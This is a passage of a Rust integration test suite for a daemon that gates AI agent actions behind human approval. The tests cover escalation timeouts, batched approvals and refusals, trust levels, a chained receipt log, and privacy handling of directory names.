    assert_eq!(ask_page(d.port, 0)["approver"]["to"], json!(["user:dev-1"]));
    past_timeout();
    let second = ask_page(d.port, 0);
    assert_eq!(second["approver"]["to"], json!(["user:lead-1"]), "{second}");
    d.stop();
}

#[test]
fn a_model_never_answers_a_question_that_timed_out() {
    let mut policy = timeout_policy(1);
    policy["capabilities"]["fs.edit.docs"]["risk"] = json!("low");
    policy["people"]["members"]["user:lead-1"]["predict"] =
        json!({"fs.edit.docs": {"paths": ["docs/**"], "per_day": 1000}});
    policy["people"]["delegations"]
        .as_array_mut()
        .expect("list")
        .push(json!({"agent": "agent:ops/*", "from": "user:lead-1"}));
    let dir = project_with("walk-predict", &policy, false);
    let d = Daemon::start(&dir, &[]);
    // The lead's model is trained past the bar, through an agent they delegated to directly.
    teach_yes_as(d.port, "agent:ops/1", "user:lead-1");
    let answers = (100..120).any(|n| {
        let a = ask_as(
            d.port,
            "agent:ops/1",
            "Edit",
            &format!("docs/m{n}.md"),
            &args_n(n),
        );
        a["predicted"]["by"] == "user:lead-1"
    });
    assert!(answers, "the model never answered, so this proves nothing");
    for k in 200..220 {
        ask_page(d.port, k);
    }
    past_timeout();
    for k in 200..220 {
        let walked = ask_page(d.port, k);
        assert_eq!(walked["result"], "escalate", "{walked}");
        assert_eq!(walked["approver"]["to"], json!(["user:lead-1"]), "{walked}");
    }
    d.stop();
}

#[test]
fn a_timeout_of_zero_stops_the_daemon_from_starting() {
    let dir = fresh_log("walk-zero");
    std::fs::write(dir.join("policy.json"), timeout_policy(0).to_string()).expect("policy");
    let out = Command::new(BIN)
        .arg("--dir")
        .arg(&dir)
        .args(["daemon", "--addr", "127.0.0.1:0"])
        .current_dir(&dir)
        .output()
        .expect("run");
    assert!(!out.status.success());
    let err = String::from_utf8_lossy(&out.stderr);
    assert!(err.contains("escalation_timeout_secs"), "{err}");
}

/// The question was first asked longer ago than the timeout and asked again inside it, with 1,000
/// seconds to spare either way. The times are in the log, so a slow machine or a clock that jumps a
/// few seconds changes nothing; live asks go through the same `Walks::record`.
#[test]
fn asking_again_does_not_restart_the_clock() {
    use mohar_core::store::FileLog;
    use mohar_core::{Action, Decision, Entry};

    let dir = project_with("walk-clock", &timeout_policy(3_600), false);
    let now = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .expect("clock")
        .as_secs();
    let mut log = FileLog::open(&dir).expect("open");
    for ago in [4_600, 2_600] {
        log.append(Entry {
            ts: rfc3339(now - ago),
            agent_id: WRITER.into(),
            action: Action {
                capability: "fs.edit.docs".into(),
                tool: "Edit".into(),
                target: "docs/p0.md".into(),
                args_sha256: args_n(0),
            },
            decision: Decision {
                result: "escalate".into(),
                level: 0,
                by: "score".into(),
                review: false,
                to: vec!["user:dev-1".into()],
            },
            person: None,
            verification: None,
        })
        .expect("append");
    }
    drop(log);

    let d = Daemon::start(&dir, &[]);
    let next = ask_page(d.port, 0);
    assert_eq!(next["approver"]["to"], json!(["user:lead-1"]), "{next}");
    d.stop();
    verify(&dir);
}

#[test]
fn an_answer_ends_the_walk_after_a_restart_too() {
    let dir = project_with("walk-replay", &timeout_policy(1), false);
    let d = Daemon::start(&dir, &[]);
    ask_page(d.port, 0);
    past_timeout();
    let second = ask_page(d.port, 0);
    let body = json!({"receipt_seq": second["receipt_seq"], "by": "user:lead-1",
        "action_sha256": second["approver"]["action_sha256"]});
    assert_eq!(post(d.port, "/v1/refuse", &body.to_string()).0, 200);
    d.stop();
    let d = Daemon::start(&dir, &[]);
    past_timeout();
    let fresh = ask_page(d.port, 0);
    assert_eq!(fresh["approver"]["to"], json!(["user:dev-1"]), "{fresh}");
    d.stop();
}

/// The routed team with docs edits low risk, so the dev's docs questions can be answered as a batch.
/// Guides are a second low-risk capability the dev holds, to show a batch keeps to one capability.
fn batch_policy() -> Value {
    let mut policy = people_policy();
    policy["capabilities"]["fs.edit.docs"]["risk"] = json!("low");
    policy["capabilities"]["fs.edit.guides"] =
        json!({"risk": "low", "reversible": true, "ceiling": 2});
    let rules = policy["rules"].as_array_mut().expect("rules");
    rules.insert(
        0,
        json!({"tools": ["Edit"], "paths": ["guides/**"], "capability": "fs.edit.guides"}),
    );
    policy["people"]["members"]["user:dev-1"]["holds"] = json!(["fs.edit.docs", "fs.edit.guides"]);
    policy
}

fn batch_list(port: u16, by: &str) -> Value {
    let (status, b) = post(port, "/v1/batch", &json!({ "by": by }).to_string());
    assert_eq!(status, 200, "{b}");
    b["batches"].clone()
}

/// The batch entry for an escalation decide answered with.
fn entry(a: &Value) -> Value {
    json!({"receipt_seq": a["receipt_seq"], "action_sha256": a["approver"]["action_sha256"]})
}

fn answer_batch(port: u16, act: &str, by: &str, batch: &[Value]) -> (u16, Value) {
    let body = json!({ "by": by, "batch": batch });
    post(port, &format!("/v1/{act}"), &body.to_string())
}

#[test]
fn related_low_risk_escalations_are_listed_and_approved_in_one_batch() {
    let dir = project_with("batch", &batch_policy(), false);
    let d = Daemon::start(&dir, &[]);
    let asked: Vec<Value> = (0..3).map(|n| ask_page(d.port, n)).collect();
    for a in &asked {
        assert_eq!(a["approver"]["to"], json!(["user:dev-1"]), "{a}");
    }
    // Asking again about the same page is the same action: listed once.
    ask_page(d.port, 0);
    // Another agent's docs edit and a code edit (medium risk, the lead's) are not in the dev's batch.
    ask_as(
        d.port,
        "agent:claude-code/docs-other",
        "Edit",
        "docs/x.md",
        SHA,
    );
    ask_as(d.port, WRITER, "Edit", "src/a.rs", SHA);

    let batches = batch_list(d.port, "user:dev-1");
    assert_eq!(batches.as_array().map(Vec::len), Some(1), "{batches}");
    let b = &batches[0];
    assert_eq!(b["agent"], WRITER);
    assert_eq!(b["capability"], "fs.edit.docs");
    let items = b["items"].as_array().expect("items");
    let listed: Vec<Value> = items
        .iter()
        .map(|i| json!({"receipt_seq": i["receipt_seq"], "action_sha256": i["action_sha256"]}))
        .collect();
    let expected: Vec<Value> = asked.iter().map(entry).collect();
    assert_eq!(listed, expected);
    assert_eq!(items[1]["action"]["target"], "docs/p1.md");
    assert_eq!(batch_list(d.port, "user:lead-1"), json!([]));

    let (status, ok) = answer_batch(d.port, "approve", "user:dev-1", &expected);
    assert_eq!(status, 200, "{ok}");
    assert_eq!(ok["receipt_seqs"].as_array().map(Vec::len), Some(3), "{ok}");
    assert!(ok["until"].as_u64().is_some(), "{ok}");
    // Each action runs once, under its own approval.
    for n in 0..3 {
        assert_eq!(ask_page(d.port, n)["result"], "allow", "page {n}");
        assert_eq!(ask_page(d.port, n)["result"], "escalate", "page {n}");
    }
    d.stop();
    let approvals: Vec<Value> = log_of(&dir)
        .into_iter()
        .filter(|r| r["person"]["act"] == "approve")
        .collect();
    assert_eq!(approvals.len(), 3);
    for (n, r) in approvals.iter().enumerate() {
        assert_eq!(r["person"]["by"], "user:dev-1");
        assert_eq!(r["action"]["target"], format!("docs/p{n}.md"));
    }
    verify(&dir);
}

#[test]
fn a_batch_that_breaks_any_rule_is_refused_whole_and_writes_nothing() {
    let dir = project_with("batch-refused", &batch_policy(), false);
    let d = Daemon::start(&dir, &[]);
    let pages: Vec<Value> = (0..3).map(|n| ask_page(d.port, n)).collect();
    let again = ask_page(d.port, 0);
    let other = ask_as(
        d.port,
        "agent:claude-code/docs-other",
        "Edit",
        "docs/x.md",
        SHA,
    );
    let guide = ask_as(d.port, WRITER, "Edit", "guides/a.md", SHA);
    assert_eq!(guide["approver"]["to"], json!(["user:dev-1"]), "{guide}");
    let code: Vec<Value> = ["src/a.rs", "src/b.rs"]
        .iter()
        .map(|t| ask_as(d.port, WRITER, "Edit", t, SHA))
        .collect();
    let (p0, p1) = (entry(&pages[0]), entry(&pages[1]));
    let wrong_hash = json!({"receipt_seq": pages[1]["receipt_seq"], "action_sha256": SHA});
    let unknown = json!({"receipt_seq": 999, "action_sha256": SHA});
    // Distinct, so only the size refuses it (each would be a 404 otherwise).
    let too_many: Vec<Value> = (0..51)
        .map(|n| json!({"receipt_seq": 1000 + n, "action_sha256": args_n(n)}))
        .collect();
    let before = std::fs::read_to_string(dir.join("receipts.jsonl")).expect("log");
    let dev = "user:dev-1";
    for (act, by, batch, status) in [
        ("approve", dev, vec![p0.clone()], 400),
        ("approve", dev, too_many, 400),
        ("approve", dev, vec![p0.clone(), p0.clone()], 400),
        ("approve", dev, vec![p0.clone(), entry(&again)], 400),
        ("approve", dev, vec![p0.clone(), wrong_hash], 409),
        ("refuse", dev, vec![p0.clone(), unknown], 404),
        ("approve", dev, vec![p0.clone(), entry(&other)], 409),
        ("approve", dev, vec![p0.clone(), entry(&guide)], 409),
        ("approve", "user:owner-1", vec![p0.clone(), p1.clone()], 403),
        (
            "approve",
            "user:lead-1",
            vec![entry(&code[0]), entry(&code[1])],
            409,
        ),
        ("approve", "", vec![p0.clone(), p1.clone()], 400),
    ] {
        let (got, why) = answer_batch(d.port, act, by, &batch);
        assert_eq!(got, status, "{by} {batch:?}: {why}");
    }
    for wrong in [
        json!({"by": dev, "batch": [p0, p1], "receipt_seq": 1}),
        json!({"by": dev, "batch": [{"receipt_seq": 1}, {"receipt_seq": 2}]}),
        json!({"batch": [p0, p1]}),
    ] {
        assert_eq!(
            post(d.port, "/v1/approve", &wrong.to_string()).0,
            400,
            "{wrong}"
        );
    }
    assert_eq!(post(d.port, "/v1/batch", "{}").0, 400);
    assert_eq!(post(d.port, "/v1/batch", r#"{"by": ""}"#).0, 400);
    assert_eq!(
        std::fs::read_to_string(dir.join("receipts.jsonl")).expect("log"),
        before
    );
    // Nothing was answered: every page is still waiting.
    assert_eq!(
        batch_list(d.port, dev)[0]["items"].as_array().map(Vec::len),
        Some(3)
    );
    d.stop();
}

#[test]
fn a_capability_that_needs_two_people_or_cannot_be_undone_is_never_batched() {
    let mut two = batch_policy();
    two["gates"] = json!({"two_person": ["fs.edit.docs"]});
    let mut final_ = batch_policy();
    final_["capabilities"]["fs.edit.docs"]["reversible"] = json!(false);
    for (name, policy) in [("batch-two", two), ("batch-final", final_)] {
        let dir = project_with(name, &policy, false);
        let d = Daemon::start(&dir, &[]);
        let pages: Vec<Value> = (0..2).map(|n| ask_page(d.port, n)).collect();
        let to = pages[0]["approver"]["to"][0]
            .as_str()
            .expect("asked")
            .to_string();
        assert_eq!(batch_list(d.port, &to), json!([]), "{name}");
        let batch = [entry(&pages[0]), entry(&pages[1])];
        let (status, why) = answer_batch(d.port, "approve", &to, &batch);
        assert_eq!(status, 409, "{name}: {why}");
        d.stop();
    }
}

#[test]
fn a_refused_batch_closes_each_question_and_a_restart_lists_what_is_left() {
    let dir = project_with("batch-restart", &batch_policy(), false);
    let d = Daemon::start(&dir, &[]);
    let pages: Vec<Value> = (0..4).map(|n| ask_page(d.port, n)).collect();
    let (status, ok) = answer_batch(
        d.port,
        "refuse",
        "user:dev-1",
        &[entry(&pages[0]), entry(&pages[1])],
    );
    assert_eq!(status, 200, "{ok}");
    assert_eq!(ok["until"], Value::Null, "{ok}");
    d.stop();
    let d = Daemon::start(&dir, &[]);
    let left = batch_list(d.port, "user:dev-1");
    let seqs: Vec<&Value> = left[0]["items"]
        .as_array()
        .expect("items")
        .iter()
        .map(|i| &i["receipt_seq"])
        .collect();
    assert_eq!(
        seqs,
        vec![&pages[2]["receipt_seq"], &pages[3]["receipt_seq"]]
    );
    let (status, ok) = answer_batch(
        d.port,
        "approve",
        "user:dev-1",
        &[entry(&pages[2]), entry(&pages[3])],
    );
    assert_eq!(status, 200, "{ok}");
    assert_eq!(ask_page(d.port, 0)["result"], "escalate");
    assert_eq!(ask_page(d.port, 3)["result"], "allow");
    d.stop();
    verify(&dir);
}

/// Failures on record for the agent behind escalation `a`, as `/v1/escalation` shows a person.
fn failures_shown(port: u16, a: &Value) -> Value {
    let body = json!({ "receipt_seq": a["receipt_seq"] }).to_string();
    let (status, shown) = post(port, "/v1/escalation", &body);
    assert_eq!(status, 200, "{shown}");
    shown["failures"].clone()
}

#[test]
fn a_refusal_that_says_the_action_was_wrong_counts_against_the_agent() {
    let dir = routed_project("refuse-wrong");
    let agent = "agent:claude-code/docs-writer";
    let d = Daemon::start(&dir, &[]);
    let refuse = |a: &Value, wrong: Option<bool>| {
        let mut body = json!({"receipt_seq": a["receipt_seq"], "by": "user:lead-1",
            "action_sha256": a["approver"]["action_sha256"]});
        if let Some(w) = wrong {
            body["wrong"] = json!(w);
        }
        post(d.port, "/v1/refuse", &body.to_string())
    };
    let first = ask_as(d.port, agent, "Edit", "src/a.rs", SHA);
    assert_eq!(failures_shown(d.port, &first), 0);
    let (status, r) = refuse(&first, Some(true));
    assert_eq!(status, 200, "{r}");
    let second = ask_as(d.port, agent, "Edit", "src/b.rs", SHA);
    assert_eq!(failures_shown(d.port, &second), 1, "counted live");
    // A refusal for any other reason, said or left out, records nothing about the agent.
    assert_eq!(refuse(&second, Some(false)).0, 200);
    let third = ask_as(d.port, agent, "Edit", "src/c.rs", SHA);
    assert_eq!(refuse(&third, None).0, 200);
    let fourth = ask_as(d.port, agent, "Edit", "src/d.rs", SHA);
    assert_eq!(failures_shown(d.port, &fourth), 1);
    d.stop();
    let log = log_of(&dir);
    let refusals: Vec<&Value> = log
        .iter()
        .filter(|r| r["person"]["act"] == "refuse")
        .map(|r| &r["person"])
        .collect();
    assert_eq!(
        refusals,
        vec![
            &json!({"act": "refuse", "by": "user:lead-1", "wrong": true}),
            &json!({"act": "refuse", "by": "user:lead-1"}),
            &json!({"act": "refuse", "by": "user:lead-1"}),
        ]
    );
    // Replay arrives at the same record.
    let d = Daemon::start(&dir, &[]);
    assert_eq!(failures_shown(d.port, &fourth), 1, "counted on replay");
    d.stop();
    verify(&dir);
}

#[test]
fn only_a_refusal_can_say_the_action_was_wrong() {
    let dir = routed_project("approve-wrong");
    let agent = "agent:claude-code/docs-writer";
    let d = Daemon::start(&dir, &[]);
    let a = ask_as(d.port, agent, "Edit", "src/a.rs", SHA);
    let before = log_of(&dir).len();
    let body = json!({"receipt_seq": a["receipt_seq"], "by": "user:lead-1",
        "action_sha256": a["approver"]["action_sha256"], "wrong": true});
    let (status, r) = post(d.port, "/v1/approve", &body.to_string());
    assert_eq!(status, 400, "{r}");
    assert_eq!(log_of(&dir).len(), before, "nothing written");
    // The escalation is still open and can be approved plainly.
    let body = json!({"receipt_seq": a["receipt_seq"], "by": "user:lead-1",
        "action_sha256": a["approver"]["action_sha256"]});
    assert_eq!(post(d.port, "/v1/approve", &body.to_string()).0, 200);
    d.stop();
}

#[test]
fn a_batch_refused_as_wrong_counts_each_action_once() {
    let dir = project_with("batch-wrong", &batch_policy(), false);
    let d = Daemon::start(&dir, &[]);
    let pages: Vec<Value> = (0..3).map(|n| ask_page(d.port, n)).collect();
    let body = json!({ "by": "user:dev-1", "batch": [entry(&pages[0]), entry(&pages[1])],
        "wrong": true });
    let (status, ok) = post(d.port, "/v1/refuse", &body.to_string());
    assert_eq!(status, 200, "{ok}");
    assert_eq!(failures_shown(d.port, &pages[2]), 2);
    d.stop();
    let d = Daemon::start(&dir, &[]);
    assert_eq!(failures_shown(d.port, &pages[2]), 2, "counted on replay");
    d.stop();
    verify(&dir);
}

#[test]
fn refuse_wrong_on_the_command_line_counts_against_the_agent() {
    let dir = routed_project("answer-cli-wrong");
    let agent = "agent:claude-code/docs-writer";
    let d = Daemon::start(&dir, &[]);
    let url = d.url();
    let first = ask_as(d.port, agent, "Edit", "src/a.rs", SHA);
    let (code, out, _) = answer_cli(
        &url,
        "refuse",
        &first["receipt_seq"],
        "user:lead-1",
        &["--wrong"],
        "y\n",
    );
    assert_eq!(code, 0, "{out}");
    assert!(
        out.contains("refuse this exact action as wrong as user:lead-1"),
        "{out}"
    );
    let second = ask_as(d.port, agent, "Edit", "src/b.rs", SHA);
    let (code, out, _) = answer_cli(
        &url,
        "refuse",
        &second["receipt_seq"],
        "user:lead-1",
        &[],
        "n\n",
    );
    assert_eq!(code, 1);
    assert!(
        out.contains("record   level 0, 0 verified passes, 1 failure\n"),
        "{out}"
    );
    d.stop();
}

#[test]
fn on_replay_a_wrong_refusal_counts_only_if_it_closed_something_and_never_rides_an_approval() {
    use mohar_core::store::FileLog;
    use mohar_core::{Action, Decision, Entry, Person};

    let dir = routed_project("wrong-replay");
    let agent = "agent:claude-code/docs-writer";
    let d = Daemon::start(&dir, &[]);
    let a = ask_as(d.port, agent, "Edit", "src/a.rs", SHA);
    d.stop();
    // Receipts another writer could leave: a wrong refusal of an action nobody was asked about, and an
    // approval that says wrong, which only a refusal may.
    let mut log = FileLog::open(&dir).expect("open");
    let now = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .expect("clock")
        .as_secs();
    for (target, act, until) in [
        ("src/z.rs", "refuse", None),
        ("src/a.rs", "approve", Some(now + 3_600)),
    ] {
        log.append(Entry {
            ts: rfc3339(now),
            agent_id: agent.into(),
            action: Action {
                capability: "fs.edit.code".into(),
                tool: "Edit".into(),
                target: target.into(),
                args_sha256: SHA.into(),
            },
            decision: Decision {
                result: "allow".into(),
                level: 0,
                by: "human".into(),
                review: false,
                to: Vec::new(),
            },
            verification: None,
            person: Some(Person {
                act: act.into(),
                by: "user:lead-1".into(),
                lesson: None,
                until,
                wrong: true,
            }),
        })
        .expect("append");
    }
    drop(log);
    let d = Daemon::start(&dir, &[]);
    // Still open, so the approval changed nothing, and no failure is on record.
    assert_eq!(failures_shown(d.port, &a), 0);
    assert_eq!(
        ask_as(d.port, agent, "Edit", "src/a.rs", SHA)["result"],
        "escalate"
    );
    d.stop();
}

/// Every agent and capability in a `/v1/trust` answer, keyed, with the moment of reading taken out.
fn trust_rows(answer: &Value) -> Vec<Value> {
    answer["trust"].as_array().expect("trust rows").clone()
}

/// Two `/v1/trust` rows read a little apart describe the same standing: everything equal, figures
/// that fade with age within a hair.
fn same_standing(a: &Value, b: &Value) {
    for key in ["evidence", "lower_bound"] {
        let (x, y) = (a[key].as_f64().expect(key), b[key].as_f64().expect(key));
        assert!((x - y).abs() < 1e-3, "{key}: {a} vs {b}");
    }
    let strip = |v: &Value| {
        let mut v = v.clone();
        v["evidence"] = Value::Null;
        v["lower_bound"] = Value::Null;
        v
    };
    assert_eq!(strip(a), strip(b));
}

#[test]
fn trust_read_from_the_daemon_matches_a_replay_of_the_log() {
    let dir = fresh_log("trust-read");
    let worker = "agent:claude-code/docs-writer";
    earn_docs_trust(&dir, worker);
    let d = Daemon::start(&dir, &[]);
    let ask = |agent: &str| {
        let b = json!({"agent": agent, "tool": "Edit", "target": "docs/a.md", "args_sha256": SHA});
        post(d.port, "/v1/decide", &b.to_string()).1
    };
    let earned = ask(worker);
    assert_eq!(earned["result"], "allow", "{earned}");
    let (s, _) = post(
        d.port,
        "/v1/outcome",
        &json!({"receipt_seq": earned["receipt_seq"], "verifier": "tests", "result": "pass", "evidence_sha256": SHA}).to_string(),
    );
    assert_eq!(s, 200);
    ask("agent:claude-code/new");
    let (s, live) = post(d.port, "/v1/trust", "{}");
    assert_eq!(s, 200, "{live}");
    d.stop();

    // Figures checked on their own, from what was written: 40 passes 20 days ago and one now.
    let rows = trust_rows(&live);
    assert_eq!(rows.len(), 2, "{live}");
    let w = &rows[0];
    assert_eq!(
        (w["agent"].as_str(), w["capability"].as_str()),
        (Some(worker), Some("fs.edit.docs"))
    );
    assert_eq!(
        (
            w["level"].as_u64(),
            w["passed"].as_u64(),
            w["failed"].as_u64()
        ),
        (Some(1), Some(41), Some(0))
    );
    // Supervised was earned during the writes 20 days ago, so the clock started then, not at the
    // first decision after the daemon came up.
    assert_eq!(w["days_at_level"], 20, "{w}");
    let faded = 40.0 * 0.5_f64.powf(20.0 / 30.0) + 1.0;
    assert!(
        (w["evidence"].as_f64().expect("evidence") - faded).abs() < 1e-3,
        "{w}"
    );
    assert_eq!(w["latest"]["passed"], true);
    assert_eq!(w["latest"]["verifier"], "tests");
    assert_eq!(w["next"]["level"], 2);
    assert_eq!(w["next"]["waiting_on"], json!(["outcomes", "lower_bound"]));
    let stranger = &rows[1];
    assert_eq!(
        (stranger["level"].as_u64(), stranger["passed"].as_u64()),
        (Some(0), Some(0))
    );
    assert_eq!(
        (&stranger["since"], &stranger["latest"]),
        (&Value::Null, &Value::Null)
    );
    let log = std::fs::read_to_string(dir.join("receipts.jsonl")).expect("log");
    assert_eq!(live["log"]["receipts"], log.lines().count());

    // A fresh daemon has only the log to go on. It must report the same standing.
    let d = Daemon::start(&dir, &[]);
    let (_, replayed) = post(d.port, "/v1/trust", "{}");
    assert_eq!(replayed["log"], live["log"], "same log, same head");
    let again = trust_rows(&replayed);
    assert_eq!(again.len(), rows.len());
    for (a, b) in rows.iter().zip(&again) {
        same_standing(a, b);
    }
}

#[test]
fn recent_receipts_follow_the_chain_and_bad_reads_are_refused() {
    let dir = fresh_log("receipts-read");
    // 14 times 80 receipts: more than the daemon keeps in memory.
    for i in 0..14 {
        earn_trust(
            &dir,
            &format!("agent:test/{i}"),
            "fs.edit.docs",
            "docs/a.md",
        );
    }
    let d = Daemon::start(&dir, &[]);
    let (s, latest) = post(d.port, "/v1/receipts", "{}");
    assert_eq!(s, 200, "{latest}");
    let rows = latest["receipts"].as_array().expect("receipts");
    assert_eq!(rows.len(), 100, "the default page");
    assert_eq!(rows[99]["receipt"]["seq"], 1_119);
    assert_eq!(latest["log"]["head"], rows[99]["hash"]);
    assert_eq!(latest["log"]["receipts"], 1_120);
    assert_eq!(latest["oldest"], 120, "the newest 1,000 are kept");
    assert_eq!(latest["gap"], false);
    for pair in rows.windows(2) {
        assert_eq!(pair[1]["receipt"]["prev"], pair[0]["hash"], "chained");
        assert_eq!(
            pair[1]["receipt"]["seq"].as_u64(),
            pair[0]["receipt"]["seq"].as_u64().map(|n| n + 1)
        );
    }
    let (_, page) = post(d.port, "/v1/receipts", r#"{"after": 500, "limit": 3}"#);
    let seqs: Vec<u64> = page["receipts"]
        .as_array()
        .expect("receipts")
        .iter()
        .filter_map(|r| r["receipt"]["seq"].as_u64())
        .collect();
    assert_eq!(seqs, [501, 502, 503]);
    assert_eq!(page["gap"], false);
    let (_, old) = post(d.port, "/v1/receipts", r#"{"after": 5, "limit": 1}"#);
    assert_eq!(old["gap"], true, "receipts 6 to 119 aren't kept: {old}");
    assert_eq!(old["receipts"][0]["receipt"]["seq"], 120);
    let (_, edge) = post(d.port, "/v1/receipts", r#"{"after": 119, "limit": 1}"#);
    assert_eq!(edge["gap"], false, "nothing missed");
    let (_, done) = post(d.port, "/v1/receipts", r#"{"after": 1119}"#);
    assert_eq!(done["receipts"], json!([]));

    // A write after start shows up as the newest receipt.
    let b = json!({"agent": "agent:test/new", "tool": "Read", "target": "docs/a.md", "args_sha256": SHA});
    let (_, decided) = post(d.port, "/v1/decide", &b.to_string());
    let (_, tail) = post(d.port, "/v1/receipts", r#"{"after": 1119}"#);
    assert_eq!(
        tail["receipts"][0]["receipt"]["seq"],
        decided["receipt_seq"]
    );
    assert_eq!(tail["receipts"][0]["receipt"]["prev"], rows[99]["hash"]);
    assert_eq!(tail["oldest"], 121, "one in, one out");

    for wrong in [
        "[]",
        "null",
        r#"{"after": -1}"#,
        r#"{"limit": 0}"#,
        r#"{"limit": 1001}"#,
        r#"{"since": 3}"#,
    ] {
        assert_eq!(post(d.port, "/v1/receipts", wrong).0, 400, "{wrong}");
    }
    for wrong in ["[]", r#"{"agent": "x"}"#, "not json"] {
        assert_eq!(post(d.port, "/v1/trust", wrong).0, 400, "{wrong}");
    }
    let (s, _) = raw(
        d.port,
        "GET /v1/trust HTTP/1.1\r\nHost: x\r\nContent-Length: 0\r\n\r\n",
    );
    assert_eq!(
        s, 405,
        "reads are POSTs with a JSON body, like every other endpoint"
    );
}

/// A policy whose people come from a SCIM export in the project root, beside the log directory.
fn directory_policy(dir: &Path) -> Value {
    let root = dir.parent().expect("project root");
    let export = json!({"schemas": ["urn:ietf:params:scim:api:messages:2.0:ListResponse"], "Resources": [
        {"id": "1", "userName": "user:dev-1", "displayName": "Zanele Quartermaine", "title": "Developer",
         "urn:ietf:params:scim:schemas:extension:enterprise:2.0:User": {"department": "Ledger Squad"}},
        {"id": "2", "userName": "user:owner-1", "displayName": "Bartholomew Ironside"}]});
    let name = format!(
        "{}-users.json",
        dir.file_name().and_then(|n| n.to_str()).expect("name")
    );
    std::fs::write(root.join(&name), export.to_string()).expect("export");
    json!({"version": 1,
        "capabilities": {"fs.edit.docs": {"risk": "medium", "reversible": true, "ceiling": 2}},
        "rules": [{"tools": ["Edit"], "paths": ["**"], "capability": "fs.edit.docs"}],
        "people": {"owners": ["user:owner-1"], "directory": name,
                   "members": {"user:dev-1": {"holds": ["fs.edit.docs"]}},
                   "delegations": [{"agent": "agent:claude-code/docs-*", "from": "user:dev-1"}]}})
}

#[test]
fn people_come_from_the_directory_and_no_name_enters_the_log() {
    let dir = fresh_log("people");
    std::fs::write(dir.join("policy.json"), directory_policy(&dir).to_string()).expect("policy");
    let d = Daemon::start(&dir, &[]);
    let docs = "agent:claude-code/docs-writer";
    let other = "agent:codex/stray";
    let b = json!({"agent": docs, "tool": "Edit", "target": "docs/a.md", "args_sha256": SHA});
    let (_, q) = post(d.port, "/v1/decide", &b.to_string());
    assert_eq!(q["result"], "escalate", "{q}");
    let (_, e) = post(
        d.port,
        "/v1/escalation",
        &json!({"receipt_seq": q["receipt_seq"]}).to_string(),
    );
    let (s, a) = post(
        d.port,
        "/v1/approve",
        &json!({"receipt_seq": q["receipt_seq"], "by": "user:dev-1", "action_sha256": e["action_sha256"]}).to_string(),
    );
    assert_eq!(s, 200, "{a}");

    let (s, v) = post(
        d.port,
        "/v1/people",
        &json!({"agents": [docs, other]}).to_string(),
    );
    assert_eq!(s, 200, "{v}");
    assert_eq!(v["strict"], false);
    assert_eq!(
        v["people"],
        json!([
            {"id": "user:owner-1", "name": "Bartholomew Ironside", "title": null, "team": null},
            {"id": "user:dev-1", "name": "Zanele Quartermaine", "title": "Developer", "team": "Ledger Squad"}
        ])
    );
    // An agent is someone's only through a delegation in the policy; the rest belong to nobody.
    assert_eq!(
        v["agents"],
        json!([{"id": docs, "runs_for": "user:dev-1"}, {"id": other, "runs_for": null}])
    );

    for wrong in [
        "{}",
        "[]",
        r#"{"agents": "x"}"#,
        r#"{"agents": [""]}"#,
        r#"{"agents": [1]}"#,
        r#"{"agents": [], "x": 1}"#,
    ] {
        assert_eq!(post(d.port, "/v1/people", wrong).0, 400, "{wrong}");
    }
    let many: Vec<String> = (0..1001).map(|i| format!("agent:x/{i}")).collect();
    assert_eq!(
        post(d.port, "/v1/people", &json!({"agents": many}).to_string()).0,
        400
    );
    let long = "a".repeat(513);
    assert_eq!(
        post(d.port, "/v1/people", &json!({"agents": [long]}).to_string()).0,
        400
    );
    d.stop();

    // The log holds ids only: no name, title or team from the export is in any file it wrote.
    for entry in std::fs::read_dir(&dir).expect("log dir") {
        let path = entry.expect("entry").path();
        if path.file_name().is_some_and(|n| n == "policy.json") || path.is_dir() {
            continue;
        }
        let text = String::from_utf8_lossy(&std::fs::read(&path).expect("read")).to_string();
        for name in [
            "Zanele",
            "Quartermaine",
            "Bartholomew",
            "Ironside",
            "Ledger Squad",
            "Developer",
        ] {
            assert!(!text.contains(name), "{name} in {}", path.display());
        }
    }
}

#[test]
fn a_strict_privacy_log_names_people_by_pseudonym_until_they_are_erased() {
    let dir =
        std::env::temp_dir().join(format!("mohar-daemon-people-strict-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    let ok = Command::new(BIN)
        .arg("--dir")
        .arg(&dir)
        .args(["init", "--strict-privacy"])
        .status()
        .expect("init");
    assert!(ok.success());
    std::fs::write(dir.join("policy.json"), directory_policy(&dir).to_string()).expect("policy");
    let docs = "agent:claude-code/docs-writer";
    let stray = "agent:codex/stray";
    let d = Daemon::start(&dir, &[]);
    for agent in [docs, stray] {
        let b = json!({"agent": agent, "tool": "Edit", "target": "docs/a.md", "args_sha256": SHA});
        let (_, q) = post(d.port, "/v1/decide", &b.to_string());
        assert_eq!(q["result"], "escalate", "{q}");
    }
    d.stop();

    // The page only sees what the log holds, so it asks by pseudonym.
    let ids = dir.join("identities.jsonl");
    let lines: Vec<Value> = std::fs::read_to_string(&ids)
        .expect("identities")
        .lines()
        .map(|l| serde_json::from_str(l).expect("line"))
        .collect();
    let ps = |clear: &str| -> String {
        lines
            .iter()
            .find(|l| l["value"] == clear)
            .and_then(|l| l["id"].as_str())
            .unwrap_or_else(|| panic!("{clear} not in identities.jsonl"))
            .to_string()
    };
    let (p_docs, p_stray, p_dev, p_owner) =
        (ps(docs), ps(stray), ps("user:dev-1"), ps("user:owner-1"));
    let ask = |port: u16| {
        let (s, v) = post(
            port,
            "/v1/people",
            &json!({"agents": [p_docs, p_stray, docs]}).to_string(),
        );
        assert_eq!(s, 200, "{v}");
        v
    };

    let d = Daemon::start(&dir, &[]);
    let v = ask(d.port);
    assert_eq!(v["strict"], true);
    assert_eq!(
        v["people"],
        json!([
            {"id": p_owner, "name": "Bartholomew Ironside", "title": null, "team": null},
            {"id": p_dev, "name": "Zanele Quartermaine", "title": "Developer", "team": "Ledger Squad"}
        ])
    );
    // Delegations match the clear id behind the pseudonym; the answer names the person as the log
    // does. A clear id isn't how a strict log names an agent, so it belongs to nobody.
    assert_eq!(
        v["agents"],
        json!([
            {"id": p_docs, "runs_for": p_dev},
            {"id": p_stray, "runs_for": null},
            {"id": docs, "runs_for": null}
        ])
    );
    let text = v.to_string();
    for clear in ["user:dev-1", "user:owner-1", "agent:codex"] {
        assert!(!text.contains(clear), "{clear} in {text}");
    }
    d.stop();

    // Erase the docs agent, and point the stray agent's pseudonym at a clear id a delegation would
    // match: an edited line whose pseudonym isn't the value's own maps nothing back.
    let kept: Vec<String> = lines
        .iter()
